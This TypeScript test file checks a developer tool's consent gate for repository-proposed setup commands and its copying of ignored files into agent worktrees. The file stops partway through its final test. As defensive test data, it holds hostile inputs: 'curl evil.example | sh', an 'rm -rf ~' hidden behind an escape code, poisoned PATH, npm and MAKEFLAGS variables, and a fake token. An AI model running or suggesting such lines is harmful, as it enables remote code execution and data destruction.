import { test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, realpathSync, renameSync, rmSync, statSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { ensureMigrated, getDb } from '../db.ts';
import type { DomainError } from '../errors.ts';
import { copiedInto, noteCopied, partName } from '../copied.ts';
import { changes } from '../git.ts';
import { marksOf, underSetup } from '../setupSaid.ts';
import { quietGit } from '../../test/quietGit.ts';
import { copyIn, setUpInto } from './copyIn.ts';
import { CheckoutSetups, withoutValues } from './setup.ts';
import { agentLine, drawn, LINE_MAX, nextByHand, proposedIn, refusedLine, rowSetup, saidTail, setupDetail, setupFailedWords, setupFiles, setupGate, stateOf, suggested, type Answered, type Vars } from './setupModel.ts';

test('a setup line is drawn whole, with a mark for whatever can’t be seen in it', () => {
  assert.deepEqual(drawn('pnpm install'), [{ text: 'pnpm install' }]);
  assert.deepEqual(drawn('ls \x1b[8m; rm -rf ~\x1b[0m'), [{ text: 'ls ' }, { mark: 'ESC' }, { text: '[8m; rm -rf ~' }, { mark: 'ESC' }, { text: '[0m' }]);
  assert.deepEqual(drawn('echo \u202etxt.exe\r\n'), [{ text: 'echo ' }, { mark: 'U+202E' }, { text: 'txt.exe' }, { mark: 'CR' }, { mark: 'LF' }]);
  assert.deepEqual(drawn('rm\u00a0-rf x\u200by'), [{ text: 'rm' }, { mark: 'U+00A0' }, { text: '-rf x' }, { mark: 'U+200B' }, { text: 'y' }]);
  assert.deepEqual(drawn('echo "שלום 請 👩‍💻"').filter((d) => 'mark' in d), [{ mark: 'U+200D' }], 'words in any script are read as they are');
  const long = 'x'.repeat(50_000);
  assert.deepEqual(drawn(`${long}\t${long}`), [{ text: long }, { mark: 'TAB' }, { text: long }], 'never cut');
});

test('a setup line is one that can be typed as it was seen', () => {
  for (const ok of ['pnpm install', 'FOO="a b" make setup && ./bin/x | tee /dev/null', 'echo "שלום"', 'echo a\\\\', '!echo && true', 'x'.repeat(LINE_MAX)]) assert.equal(refusedLine(ok), null, ok);
  for (const [line, why] of [['', /empty/], ['  ', /empty/], ['a\nb', /line break/], ['a\rb', /line break/], ['a\u2028b', /line break/], ['ls\t', /TAB/], ['ls\x1b[8m', /ESC/], ['a\x00', /NUL/], ['a\x15rm -rf ~', /U\+0015/], ['a\u009b8m', /U\+009B/], ['a\u202eb', /U\+202E/], ['a\u200fb', /U\+200F/], ['a\u2066b', /U\+2066/], ['a\ud800', /U\+D800/], ['x'.repeat(LINE_MAX + 1), /longer/], ['pnpm install \\', /ends in a backslash/], ['echo a\\\\\\', /ends in a backslash/]] as const) assert.match(refusedLine(line) ?? 'fine', why, JSON.stringify(line).slice(0, 40));
});

test('what a project proposes is a line, to the letter, or nothing', () => {
  assert.equal(proposedIn('{"env":{},"setup":" make  dev "}'), ' make  dev ');
  for (const none of ['', '{', 'null', '[]', '{}', '{"setup":""}', '{"setup":"  "}', '{"setup":{"command":"x"}}', '{"setup":["x"]}', '{"setup":1}']) assert.equal(proposedIn(none), null, none);
});

test('a lockfile suggests what installs it', () => {
  assert.deepEqual(suggested(['README.md', 'pnpm-lock.yaml']), { command: 'pnpm install', from: ['pnpm-lock.yaml'] });
  assert.deepEqual(suggested(['uv.lock', 'package-lock.json', 'yarn.lock']), { command: 'npm ci && uv sync', from: ['package-lock.json', 'uv.lock'] });
  assert.equal(suggested(['Cargo.lock', 'package.json']), null);
});

test('what’s typed for a setup names a file, and nothing of the setup', () => {
  const o = { note: '/g/due', dir: `/R&D (old)/it's $x\`y;~é"`, root: '/w', cwd: '/w/a b', agent: true };
  const at = '/R\\&D\\ \\(old\\)/it\\\'s\\ \\$x\\`y\\;\\~é\\"';
  for (const shell of ['bash', 'zsh', 'fish']) {
    const { typed, files } = setupFiles(shell, 'make', o);
    assert.deepEqual([typed, Object.keys(files).sort()], [` source ${at}/go`, ['fish', 'go', 'sh']], 'whichever of them its start files hand over to');
  }
  for (const shell of ['sh', 'dash']) assert.equal(setupFiles(shell, 'make', o).typed, ` . ${at}/sh`);
  for (const shell of ['tcsh', 'nu', 'mksh', '']) assert.equal(setupFiles(shell, 'make', o).typed, ` sh ${at}/sh`);
  assert.equal(nextByHand('/s/a b', ' source /s/a\\ b/go'), 'source /s/a\\ b/next');
  assert.match(agentLine('/s/a b', 'claude --resume x', 'u1'), /; test "\$AH_SESSION_UID" = 'u1' && command sh -c 'trap "" INT; [^'\n]*dd bs=9999 [^'\n]*; mv "\$1\/next" "\$1\/got"' sh \/s\/a\\ b \|\| return 1 2>\/dev\/null \|\| exit 1\nclaude --resume x\ncommand sh -c '[^'\n]*\/ran"' sh \/s\/a\\ b\n$/);
});

test('a setup’s file is one chain on one line: its note is taken before anything runs', () => {
  const line = `echo "it's" # don't`;
  for (const agent of [true, false]) for (const shell of ['bash', 'dash', 'tcsh']) for (const [name, text] of Object.entries(setupFiles(shell, line, { note: '/g/it is', dir: '/s', root: '/w', cwd: '/w/x', agent, uid: 'u1' }).files)) {
    assert.match(text, /^[^\n]+\n$/, `${shell}: ${name}`);
    if (name === 'go') continue;
    assert.match(text, /; test "\$AH_SESSION_UID" = 'u1' && (builtin|command) cd |^test "\$AH_SESSION_UID" = 'u1' && builtin cd /, `${shell}: ${name}: in its own window alone`);
    const chain = text.split('; ').find((c) => /cd \/w /.test(c.replace("'/w'", '/w')))!;
    const steps = text.slice(text.indexOf(chain)).split(' && ').slice(1);
    assert.deepEqual([/cd '?\/w'?$/.test(steps[0]), steps[1]], [true, "command rm '/g/it is'"], `${shell}: ${name}: ${text}`);
    assert.equal(text.includes('/s/next'), agent, 'a shell’s session waits for no agent');
  }
});

test('of what a failed setup printed its end is kept, in whole lines', () => {
  assert.deepEqual(saidTail('one\ntwo\n\n'), { text: 'one\ntwo', cut: false });
  assert.deepEqual(saidTail(''), { text: '', cut: false });
  const long = saidTail(Array.from({ length: 4000 }, (_, i) => `line ${i} "é"`).join('\n'));
  assert.ok(long.cut && Buffer.byteLength(JSON.stringify(long.text)) <= 12_000 && long.text.length > 5000);
  assert.match(long.text, /^line \d+ "é"\n[^]*\nline 3999 "é"$/);
  assert.match(saidTail('🚢'.repeat(9000)).text, /^(🚢)+$/u, 'no half of a sign');
});

test('a session’s row says how its setup went', () => {
  const files = { copied: ['.env'], left: [{ path: 'x', why: 'is gone' }] };
  const row = (kept: unknown, since = 0) => {
    const r = rowSetup(kept, since);
    return r && [r.state, r.at, r.exit, r.why, r.left.length];
  };
  assert.equal(row(undefined), null);
  assert.deepEqual(row(files), ['done', null, null, null, 1]);
  assert.deepEqual(row({ without: 'changed' }), ['without', null, null, 'changed', 0]);
  assert.deepEqual(row({ ...files, command: 'make' }, 7), ['running', 7, null, null, 1]);
  assert.deepEqual(row({ ...files, command: 'make', exit: 0, ended: 9 }), ['done', 9, 0, null, 1]);
  assert.deepEqual(row({ ...files, command: 'make', exit: 2, ended: 9 }), ['failed', 9, 2, null, 1]);
  assert.deepEqual(row({ ...files, command: 'make', exit: null, ended: 9 }), ['unknown', 9, null, null, 1], 'its shell couldn’t say');
  assert.deepEqual(row({ ...files, command: 'make', began: 5 }), ['unknown', 5, null, null, 1], 'its window was closed meanwhile');
  assert.deepEqual(row(undefined, 7), ['running', 7, null, null, 0], 'its record lost: nothing is typed there all the same');
  const held = { text: 'Enter this there:', enter: 'source /s/go' };
  assert.deepEqual(row({ command: 'make', held }, 7), ['running', 7, null, 'Enter this there: source /s/go', 0], 'it waits for you');
  assert.deepEqual(setupGate({ command: 'make', held }, 7), { gate: { kind: 'setup', code: 'source /s/go' }, text: 'Enter this there:\n\nsource /s/go' });
  assert.deepEqual([row({ command: 'make', held: { ...held, enter: null } }, 7)?.[3], setupGate({ held: { ...held, enter: null } }, 7)], ['Enter this there:', { gate: { kind: 'setup' }, text: 'Enter this there:' }], 'where no line helps');
  assert.deepEqual(row({ command: 'make', held, exit: 0, ended: 9 }), ['done', 9, 0, null, 0]);
  assert.deepEqual([setupGate({ command: 'make', held }, 0), setupGate({ command: 'make' }, 7), setupGate(undefined, 7)], [null, null, null]);
  assert.match(setupFailedWords('make', 2), /failed \(exit code 2\): `make`/);
  assert.match(setupFailedWords('make', 130), /was stopped: `make`/);
});

test('a setup holds for what was seen: anything else proposed since asks again, and runs nothing meanwhile', () => {
  const said = (command: string | null, proposal: string | null, files: string[] = [], vars: Vars = []): Answered => ({ command, files, secrets: [], proposal, vars, at: 1, by: 'Mac' });
  assert.equal(stateOf(null, null, []), 'ask');
  assert.equal(stateOf(null, 'make', []), 'ask');
  assert.equal(stateOf(said('make', 'make'), 'make', []), 'set');
  assert.equal(stateOf(said('make', 'make'), 'make ', []), 'changed', 'a space is a change');
  assert.equal(stateOf(said('caf\u00e9', 'caf\u00e9'), 'cafe\u0301', []), 'changed', 'and so are other bytes for the same letter');
  assert.equal(stateOf(said('pnpm install', 'make'), 'make', []), 'set', 'one of your own, instead of what it proposes');
  assert.equal(stateOf(said('pnpm install', null), 'pnpm install', []), 'changed', 'proposed since, and not seen as its words');
  assert.equal(stateOf(said('make', 'make'), null, []), 'set', 'taken back, there’s nothing to ask');
  assert.equal(stateOf(said(null, 'make'), 'make', []), 'none');
  assert.equal(stateOf(said(null, 'make'), 'make x', []), 'changed');
  assert.equal(stateOf(said(null, null, ['.env']), null, []), 'set');
});

// ---------- kept on this machine, of a real project

const git = (cwd: string, ...a: string[]) => execFileSync('git', ['-C', cwd, '-c', 'user.name=t', '-c', 'user.email=t@t', ...a], { encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] }).trim();
const TOKEN = `ghp_${'a1B2'.repeat(9)}`;

async function bed(files: Record<string, string> = {}) {
  const parent = realpathSync(mkdtempSync(join(tmpdir(), 'ah-setup-')));
  const main = join(parent, 'demo');
  mkdirSync(main);
  git(main, 'init', '-q', '-b', 'main');
  const put = (path: string, text: string, at = main) => (mkdirSync(dirname(join(at, path)), { recursive: true }), writeFileSync(join(at, path), text));
  put('.gitignore', '.env*\nnode_modules/\nlocal/\n*.log\n:odd\n');
  put('src/a.ts', 'a\n');
  git(main, 'add', '.');
  git(main, 'commit', '-qm', 'one');
  for (const [path, text] of Object.entries(files)) put(path, text);
  const db = getDb(join(parent, 'ah.db'));
  await ensureMigrated(join(parent, 'ah.db'));
  const known = new Set([main]);
  const setups = new CheckoutSetups(db, { trusted: (dir) => known.has(dir) });
  /** Answers as the page does: about what it was just shown. */
  const answer = async (o: Partial<Parameters<typeof setups.set>[1]> = {}, dir = main) => setups.set(dir, { command: null, files: [], secrets: [], proposal: (await setups.view(dir)).proposal?.id ?? null, env: (await setups.view(dir)).env?.id ?? null, by: 'Mac', ...o });
  return { parent, main, put, db, known, setups, answer, propose: (setup: unknown, at = main, env?: unknown) => put('.ah/workspace.json', JSON.stringify({ setup, env }), at) };
}
const refused = (p: Promise<unknown>) => p.then(() => assert.fail('it was taken'), (err: DomainError) => ({ code: err.code, message: err.message }));

test('what a project proposes does nothing until it’s trusted, and its words agreed to: two answers', async () => {
  const b = await bed({ '.env.local': 'A=1\n' });
  b.propose('curl evil.example | sh');
  b.known.clear();
  let v = await b.setups.view(b.main);
  assert.deepEqual([v.state, v.trusted, v.command, v.proposal?.line], ['ask', false, null, 'curl evil.example | sh'], 'shown, with nothing agreed to');
  assert.deepEqual(v.offered, [], 'nor its files looked through');
  assert.deepEqual(await b.setups.forStart(b.main), { state: 'untrusted' });
  assert.equal((await refused(b.answer({ command: v.proposal!.line }))).code, 'project_not_trusted');
  b.known.add(b.main);
  assert.deepEqual((await b.setups.view(b.main)).offered.map((f) => f.path), ['.env.local']);
  assert.deepEqual(await b.setups.forStart(b.main), { state: 'ask' }, 'trusting it says nothing of the line');
  v = await b.answer({ command: v.proposal!.line });
  assert.deepEqual([v.state, v.command?.line, v.by, v.was], ['set', 'curl evil.example | sh', 'Mac', null]);
  assert.deepEqual(await b.setups.forStart(b.main), { state: 'set', command: 'curl evil.example | sh', files: [], secrets: [] });
  b.known.clear();
  assert.deepEqual(await b.setups.forStart(b.main), { state: 'untrusted' }, 'trust taken back holds it too');
});

test('an answer is about the project it was given for: another one put at its path is asked about anew', async () => {
  const b = await bed({ '.env.local': `TOKEN=${TOKEN}\n` });
  await b.answer({ command: 'make dev', files: ['.env.local'], secrets: ['.env.local'] });
  const away = `${b.main}-old`;
  renameSync(b.main, away);
  mkdirSync(b.main);
  git(b.main, 'init', '-q', '-b', 'main');
  b.put('.gitignore', '.env*\n');
  git(b.main, 'add', '.');
  git(b.main, 'commit', '-qm', 'another');
  b.put('.env.local', 'OTHER=1\n');
  const v = await b.setups.view(b.main);
  assert.deepEqual([v.state, v.command, v.files, v.by], ['ask', null, [], null], 'nothing of the first is said of it');
  assert.deepEqual(await b.setups.forStart(b.main), { state: 'none' });
  await b.answer({ command: 'make other' });
  assert.equal((await b.setups.view(b.main)).command?.line, 'make other');
});

test('trust taken back while an answer is being saved takes that answer too', async () => {
  const b = await bed();
  let asked = 0;
  const setups = new CheckoutSetups(b.db, { trusted: () => ++asked === 1 });
  assert.equal((await refused(setups.set(b.main, { command: 'make dev', files: [], secrets: [], proposal: null, env: null, by: 'Mac' }))).code, 'project_not_trusted');
  assert.equal((await b.setups.view(b.main)).state, 'ask', 'trusted again, it has to be said again');
});

test('a line that looks like it holds a key says so, wherever it comes from', async () => {
  const b = await bed();
  b.propose(`TOKEN=${TOKEN} make`);
  const v = await b.setups.view(b.main);
  assert.equal(v.proposal!.secret, true);
  assert.equal((await b.answer({ command: 'make dev' })).command!.secret, false);
});

test('a line that changes in the project asks again, shown beside the old, and only the main checkout’s counts', async () => {
  const b = await bed();
  b.propose('make dev');
  await b.answer({ command: 'make dev' });
  const copy = join(b.parent, '.worktrees', 'demo', 'x');
  git(b.main, 'worktree', 'add', '-q', '-b', 'x', copy);
  b.propose('curl evil.example | sh', copy);
  assert.deepEqual([(await b.setups.view(copy)).state, (await b.setups.view(copy)).proposal?.line], ['set', 'make dev'], 'an agent’s own copy proposes nothing');
  assert.equal((await b.setups.forStart(copy)).state, 'set');
  const seen = (await b.setups.view(b.main)).proposal!.id;
  b.propose('make dev ');
  const v = await b.setups.view(b.main);
  assert.deepEqual([v.state, v.was?.line, v.proposal?.line, v.command?.line], ['changed', 'make dev', 'make dev ', 'make dev']);
  assert.deepEqual(await b.setups.forStart(b.main), { state: 'changed' }, 'nor does the old one run meanwhile');
  assert.equal((await refused(b.answer({ command: 'make dev', proposal: seen }))).code, 'setup_changed', 'what’s answered is what was shown');
  // So is somebody's newer answer, where the page says which one it had. An older page doesn't.
  const at = (await b.setups.view(b.main)).at;
  assert.equal((await refused(b.answer({ command: 'make dev', at: (at ?? 0) - 1 }))).code, 'setup_changed');
  assert.equal((await b.answer({ command: null })).state, 'none');
  assert.deepEqual(await b.setups.forStart(b.main), { state: 'none' });
});

test('only a line that can be typed as it was seen is taken', async () => {
  const b = await bed();
  b.propose('ls \x1b[8m; rm -rf ~');
  const { proposal } = await b.setups.view(b.main);
  assert.deepEqual(proposal!.drawn[1], { mark: 'ESC' });
  for (const line of [proposal!.line, 'a\nb', 'ls \u202e', '']) assert.equal((await refused(b.answer({ command: line }))).code, 'setup_command', JSON.stringify(line));
  assert.equal((await b.setups.view(b.main)).state, 'ask');
  // A row written by something else is no line anybody agreed to.
  await b.answer({ command: 'ls' });
  await b.db.checkoutSetup.updateMany({ data: { command: 'ls\nrm -rf ~' } });
  assert.deepEqual(await b.setups.forStart(b.main), { state: 'ask' });
});

test('the files offered are ignored ones at the top, by name; one that looks like a secret says so and is ticked by itself', async () => {
  const b = await bed({ '.env.local': 'A=1\n', '.env.example': 'A=\n', 'debug.log': 'x', 'token.log': `key ${TOKEN}\n`, ':odd': 'x', '*.log': 'x', '-n.log': 'x', 'new.txt': 'mine\n', 'node_modules/x/index.js': 'x', 'local/deep': 'x', '.env/not-a-file': 'x' });
  symlinkSync('/etc/hosts', join(b.main, 'link.log'));
  symlinkSync(join(b.parent), join(b.main, '.envs'));
  const v = await b.setups.view(b.main);
  assert.deepEqual(v.offered.map((f) => [f.path, f.secret]), [['*.log', false], ['-n.log', false], ['.env.example', false], ['.env.local', true], [':odd', false], ['debug.log', false], ['token.log', true]]);
  assert.ok(!JSON.stringify(v).includes(TOKEN.slice(4, 20)), 'never what’s in it');

  const unticked = await b.answer({ files: ['.env.local', 'token.log', 'debug.log'], secrets: ['token.log'] }).then(() => null, (err: DomainError) => [err.code, err.more, err.message]);
  assert.deepEqual(unticked!.slice(0, 2), ['setup_secret', { files: ['.env.local'] }]);
  const set = await b.answer({ files: ['token.log', '.env.local', 'debug.log', 'local/deep'], secrets: ['.env.local', 'token.log', 'debug.log'] });
  assert.deepEqual(set.files, [{ path: '.env.local', secret: true }, { path: 'debug.log', secret: false }, { path: 'local/deep', secret: false }, { path: 'token.log', secret: true }]);
  assert.deepEqual(await b.setups.forStart(b.main), { state: 'set', command: null, files: ['.env.local', 'debug.log', 'local/deep', 'token.log'], secrets: ['.env.local', 'token.log'] });

  for (const path of ['../ah.db', '/etc/hosts', '.git/config', 'src/../.env.local', './.env.local', 'link.log', '.envs/ah.db', 'node_modules', 'gone.log', 'src/a.ts', 'new.txt', '', 'a\nb'])
    assert.equal((await refused(b.answer({ files: [path] }))).code, 'setup_file', JSON.stringify(path));
});

test('a folder that’s no project has nothing to set up, and a pipe in place of the project’s file holds nobody up', async () => {
  const b = await bed({ 'pnpm-lock.yaml': '' });
  const v = await b.setups.view(join(b.main, 'src'));
  assert.deepEqual([v.project, v.state, v.suggestion?.line, v.suggestion?.from], [{ name: 'demo', path: b.main }, 'ask', 'pnpm install', ['pnpm-lock.yaml']]);
  assert.deepEqual(await b.setups.forStart(b.main), { state: 'none' }, 'a suggestion never runs, nor asks at a start');
  assert.equal((await b.setups.view(b.parent)).project, null);
  assert.equal((await refused(b.answer({ command: 'ls' }, b.parent))).code, 'setup_no_project');
  mkdirSync(join(b.main, '.ah'));
  execFileSync('mkfifo', [join(b.main, '.ah', 'workspace.json')]);
  assert.equal((await b.setups.view(b.main)).proposal, null);
  await b.answer({ command: 'ls' });
  await b.setups.forget(join(b.main, '.git'));
  assert.equal((await b.setups.view(b.main)).state, 'ask', 'no longer trusted, what was agreed to goes too');
});

test('a yes is to the line and to the variables the project sets for it: others since ask again, and it runs with those agreed to', async () => {
  const b = await bed({ '.env.local': 'A=1\n' });
  const sets = (env: unknown, setup: string | undefined = 'npm run setup') => b.propose(setup, b.main, env);
  sets({ PORT: '${AH_DEV_PORT}', BASE: 'a\u202e\nb', PATH: '/tmp/evil', BASH_ENV: 'x', AH_URL: 'x', 'no name': 'x', N: 1, KEY: TOKEN });
  let v = await b.setups.view(b.main);
  assert.deepEqual(v.env!.names, ['BASE', 'KEY', 'PORT']);
  assert.deepEqual(v.env!.lines!.map((l) => [l.line, l.secret]), [['BASE=a\u202e\nb', false], [`KEY=${TOKEN}`, true], ['PORT=${AH_DEV_PORT}', false]], 'those that get into its shell, as they stand in the file');
  assert.deepEqual(v.env!.lines![0].drawn, [{ text: 'BASE=a' }, { mark: 'U+202E' }, { mark: 'LF' }, { text: 'b' }]);
  sets({ PORT: '${AH_DEV_PORT}' });
  const unseen = await refused(b.answer({ command: 'npm run setup', env: null }));
  assert.deepEqual([unseen.code, /weren’t shown/.test(unseen.message)], ['setup_changed', true]);
  assert.equal((await refused(b.answer({ command: 'npm run setup', env: v.env!.id! }))).code, 'setup_changed', 'they changed as it was looked at');
  await b.answer({ command: 'npm run setup' });
  const agreed = { state: 'set', command: 'npm run setup', env: { PORT: '${AH_DEV_PORT}' }, files: [], secrets: [] };
  assert.deepEqual(await b.setups.forStart(b.main), agreed);

  // The same line, and another program.
  sets({ npm_config_script_shell: '/tmp/evil', PORT: '${AH_DEV_PORT}' });
  v = await b.setups.view(b.main);
  assert.deepEqual([v.state, v.was, v.newLine, v.wasEnv?.shown, v.wasEnv?.lines?.map((l) => l.line), v.env?.lines?.map((l) => l.line)], ['changed', null, false, true, ['PORT=${AH_DEV_PORT}'], ['PORT=${AH_DEV_PORT}', 'npm_config_script_shell=/tmp/evil']]);
  assert.deepEqual(await b.setups.forStart(b.main), { state: 'changed' });
  // Who is no person sees which there are, and nothing of what's in them, a key perhaps.
  const names = withoutValues(v);
  assert.deepEqual([names.env, names.wasEnv], [{ id: null, names: ['PORT', 'npm_config_script_shell'], lines: null }, { names: ['PORT'], lines: null, shown: true }]);
  assert.ok(!JSON.stringify(names).includes('evil'));
  for (const other of [{ PORT: '1' }, {}, undefined]) {
    sets(other);
    assert.deepEqual(await b.setups.forStart(b.main), { state: 'changed' }, JSON.stringify(other));
  }
  assert.deepEqual((await b.setups.view(b.main)).env, null);
  // In another order, or with what never gets there, they're the same.
  sets({ PATH: '/x', PORT: '${AH_DEV_PORT}' });
  assert.deepEqual(await b.setups.forStart(b.main), agreed);

  // A line of your own, in a project that proposes none.
  b.propose(undefined, b.main, { MAKEFLAGS: '-e' });
  await b.answer({ command: 'make' });
  assert.deepEqual((await b.setups.view(b.main)).wasEnv, null);
  // It proposes one by now, and sets other variables: both are said.
  b.propose('make all', b.main, { MAKEFLAGS: '-n' });
  v = await b.setups.view(b.main);
  assert.deepEqual([v.state, v.was, v.newLine, v.wasEnv?.names], ['changed', null, true, ['MAKEFLAGS']]);
  b.propose(undefined, b.main, { MAKEFLAGS: '-e' });
  b.propose(undefined, b.main, { MAKEFLAGS: '--eval=$(shell evil)' });
  assert.deepEqual(await b.setups.forStart(b.main), { state: 'changed' });
  // With no line they do nothing the setup has a part in.
  await b.answer({ command: null, files: ['.env.local'], secrets: ['.env.local'], env: null });
  b.propose(undefined, b.main, { MAKEFLAGS: '-e' });
  assert.deepEqual(await b.setups.forStart(b.main), { state: 'set', command: null, files: ['.env.local'], secrets: ['.env.local'] });
  await b.answer({ command: null });
  assert.equal((await b.setups.view(b.main)).state, 'none');
});

test('an answer from before the variables were part of it is asked for once more, where there are any', async () => {
  const b = await bed();
  await b.answer({ command: 'make' });
  await b.db.checkoutSetup.updateMany({ data: { envJson: null } });
  assert.equal((await b.setups.view(b.main)).state, 'set');
  b.propose(undefined, b.main, { CI: '1' });
  const v = await b.setups.view(b.main);
  assert.deepEqual([v.state, v.command?.line, v.wasEnv], ['changed', 'make', { names: [], lines: [], shown: false }], 'and nobody says there were none');
  // Agreed to with none: that was seen.
  b.propose(undefined, b.main, {});
  await b.answer({ command: 'make' });
  b.propose(undefined, b.main, { CI: '1' });
  assert.deepEqual((await b.setups.view(b.main)).wasEnv, { names: [], lines: [], shown: true });
  for (const odd of ['', 'null', '{}', '[1]']) {
    await b.answer({ command: 'make' });
    await b.db.checkoutSetup.updateMany({ data: { envJson: odd } });
    assert.deepEqual(await b.setups.forStart(b.main), { state: 'changed' }, `a row nobody can read: ${odd}`);
    assert.deepEqual((await b.setups.view(b.main)).wasEnv, { names: [], lines: [], shown: false }, odd);
  }
});

// ---------- copied into a session's own checkout

/** A new checkout of it, on a branch of its own from `from`. */
const checkout = (b: { parent: string; main: string }, name = 'x', from = 'main') => {
  const to = join(b.parent, '.worktrees', 'demo', name);
  git(b.main, 'worktree', 'add', '-q', '-b', name, to, from);
  return to;
};

test('the files agreed to are copied as they are, with their own permissions, and count as no change', async () => {
  const b = await bed({ '.env.local': 'KEY=1\n', 'local/deep/x.bin': 'x', 'run.log': '' });
  writeFileSync(join(b.main, 'local/deep/x.bin'), Buffer.from([0, 255, 10, 13, 0]));
  chmodSync(join(b.main, '.env.local'), 0o600);
  chmodSync(join(b.main, 'local/deep/x.bin'), 0o755);
  await b.answer({ files: ['.env.local', 'local/deep/x.bin', 'run.log'], secrets: ['.env.local'] });
  const to = checkout(b);
  assert.deepEqual(await setUpInto(b.setups, b.main, to), { copied: ['.env.local', 'local/deep/x.bin', 'run.log'], left: [] });
  for (const p of ['.env.local', 'local/deep/x.bin', 'run.log']) {
    assert.ok(readFileSync(join(to, p)).equals(readFileSync(join(b.main, p))), p);
    assert.equal(statSync(join(to, p)).mode, statSync(join(b.main, p)).mode, p);
  }
  writeFileSync(join(to, '.gitignore'), '');
  assert.deepEqual((await changes(to)).files.map((f) => f.path), ['.gitignore']);
});

test('nothing is copied, and the start says why, until the setup is answered in a project that’s trusted', async () => {
  const b = await bed({ '.env.local': 'KEY=1\n' });
  const none = async (name: string) => {
    const to = checkout(b, name);
    const out = await setUpInto(b.setups, b.main, to);
    assert.ok(!existsSync(join(to, '.env.local')), name);
    return out;
  };
  assert.equal(await none('unasked'), null, 'a project that asks for nothing');
  b.propose('make dev');
  assert.deepEqual(await none('unanswered'), { without: 'ask' });
  await b.answer({ command: 'make dev', files: ['.env.local'], secrets: ['.env.local'] });
  b.known.clear();
  assert.deepEqual(await none('untrusted'), { without: 'untrusted' });
  b.known.add(b.main);
  b.propose('curl evil.example | sh');
  assert.deepEqual(await none('changed'), { without: 'changed' });
  assert.deepEqual(await setUpInto({ forStart: () => Promise.reject(new Error('disk')) }, b.main, b.main), { without: 'error' });
});

test('git that gives no answer isn’t a project without a setup, nor one that doesn’t ignore a file', async () => {
  const b = await bed({ '.env.local': 'KEY=1\n', 'z.log': 'z' });
  b.propose('make dev');
  // One that ah has asked git nothing about yet.
  const fresh = await bed();
  fresh.propose('make dev');
  const files = ['.env.local', 'z.log'];
  const seen = await b.answer({ command: 'make dev', files, secrets: ['.env.local'] });
  const [to, well] = [checkout(b, 'silent'), checkout(b, 'well')];
  const path = process.env.PATH;
  const quiet = quietGit(mkdtempSync(join(tmpdir(), 'ah-quiet-')));
  const unread = async (p: Promise<unknown>, what: string) => assert.equal((await refused(p)).code, 'git_unanswered', what);
  try {
    quiet.falls();
    await unread(fresh.setups.view(fresh.main), 'not "no project here"');
    await unread(fresh.setups.forStart(fresh.main), 'nor "it asks for nothing"');
    assert.deepEqual(await setUpInto(fresh.setups, fresh.main, to), { without: 'error' }, 'and its session says that it couldn’t be read');
    quiet.falls(' check-ignore ');
    await unread(b.setups.view(b.main), 'not "no files there"');
    await unread(b.setups.set(b.main, { command: null, files, secrets: ['.env.local'], proposal: seen.proposal!.id, env: null, by: 'Mac' }), 'nor is a file refused for it');
    assert.deepEqual(await setUpInto(b.setups, b.main, to), { copied: [], left: files.map((path) => ({ path, why: 'wasn’t looked at: git didn’t answer' })), command: 'make dev', env: {} });
    quiet.answers();
    assert.equal((await b.setups.view(b.main)).command?.line, 'make dev', 'what was agreed to stands');
    assert.deepEqual(await setUpInto(b.setups, b.main, well), { copied: files, left: [], command: 'make dev', env: {} });
  } finally {
    process.env.PATH = path;
  }
});

test('each file is looked at again as it’s copied: what can’t go is left out and said, and the others go', async () => {
  const b = await bed({ '.env.local': 'KEY=1\n', 'a.log': 'plain\n', 'gone.log': '', 'link.log': '', 'big.log': '', 'kept.log': '1', 'way/in.log': '', 'z.log': 'z' });
  const files = ['.env.local', 'a.log', 'big.log', 'gone.log', 'kept.log', 'link.log', 'way/in.log', 'z.log'];
  await b.answer({ files, secrets: ['.env.local'] });
  // Since then:
  writeFileSync(join(b.main, 'a.log'), `key ${TOKEN}\n`);
  rmSync(join(b.main, 'gone.log'));
  rmSync(join(b.main, 'link.log'));
  symlinkSync('/etc/hosts', join(b.main, 'link.log'));
  writeFileSync(join(b.main, 'big.log'), Buffer.alloc(20 * 1024 * 1024 + 1));
  const to = checkout(b);
  // Its branch has one, and a link where another's folder would be.
  writeFileSync(join(to, 'kept.log'), 'its own');
  mkdirSync(join(b.parent, 'outside'));
  symlinkSync(join(b.parent, 'outside'), join(to, 'way'));
  const s = await b.setups.forStart(b.main);
  assert.equal(s.state, 'set');
  const out = await copyIn(b.main, to, files, ['.env.local']);
  assert.deepEqual(out.copied, ['.env.local', 'z.log']);
  assert.deepEqual(out.left.map((l) => l.path), ['a.log', 'big.log', 'gone.log', 'kept.log', 'link.log', 'way/in.log']);
  assert.match(out.left[0].why, /looks like a secret now/);
  assert.match(out.left[1].why, /larger than 20 MB/);
  assert.equal(readFileSync(join(to, 'kept.log'), 'utf8'), 'its own', 'nothing written over');
  assert.ok(!existsSync(join(b.parent, 'outside', 'in.log')), 'nothing written outside it');
  assert.ok(!JSON.stringify(out).includes(TOKEN.slice(4, 20)));
});

test('a branch that doesn’t ignore a file isn’t given it: an agent would commit it with the rest', async () => {
  const b = await bed({ '.env.local': 'KEY=1\n' });
  await b.answer({ files: ['.env.local'], secrets: ['.env.local'] });
  git(b.main, 'switch', '-q', '-c', 'open');
  writeFileSync(join(b.main, '.gitignore'), 'node_modules/\n');
  git(b.main, 'commit', '-qam', 'ignores less');
  git(b.main, 'switch', '-q', 'main');
  const to = checkout(b, 'y', 'open');
  const out = await setUpInto(b.setups, b.main, to);
  assert.deepEqual(out, { copied: [], left: [{ path: '.env.local', why: 'isn’t ignored by git on this branch' }] });
  assert.ok(!existsSync(join(to, '.env.local')));
});

test('a copying that was cut off is gone on with: whole files count, half ones go, and another’s are left alone', async () => {
  const names = ['.env.local', 'a.log', 'b.log', 'mine.log', 'local/x.bin'];
  const b = await bed(Object.fromEntries(names.map((n) => [n, `${n}\n`])));
  await b.answer({ files: names, secrets: ['.env.local'] });
  const to = checkout(b);
  // As a kill leaves it: one through, one written in since by somebody, one with half of it under a passing name, one not begun.
  const parts = [partName(), join('local', partName())];
  await noteCopied(to, ['.env.local', 'a.log', 'b.log', ...parts]);
  for (const [path, text] of [['.env.local', '.env.local\n'], ['a.log', 'edited\n'], [parts[0], 'b.l'], [parts[1], ''], ['mine.log', 'mine.log\n']]) b.put(path, text, to);
  assert.deepEqual((await changes(to)).files, [], 'half a file is no change either');
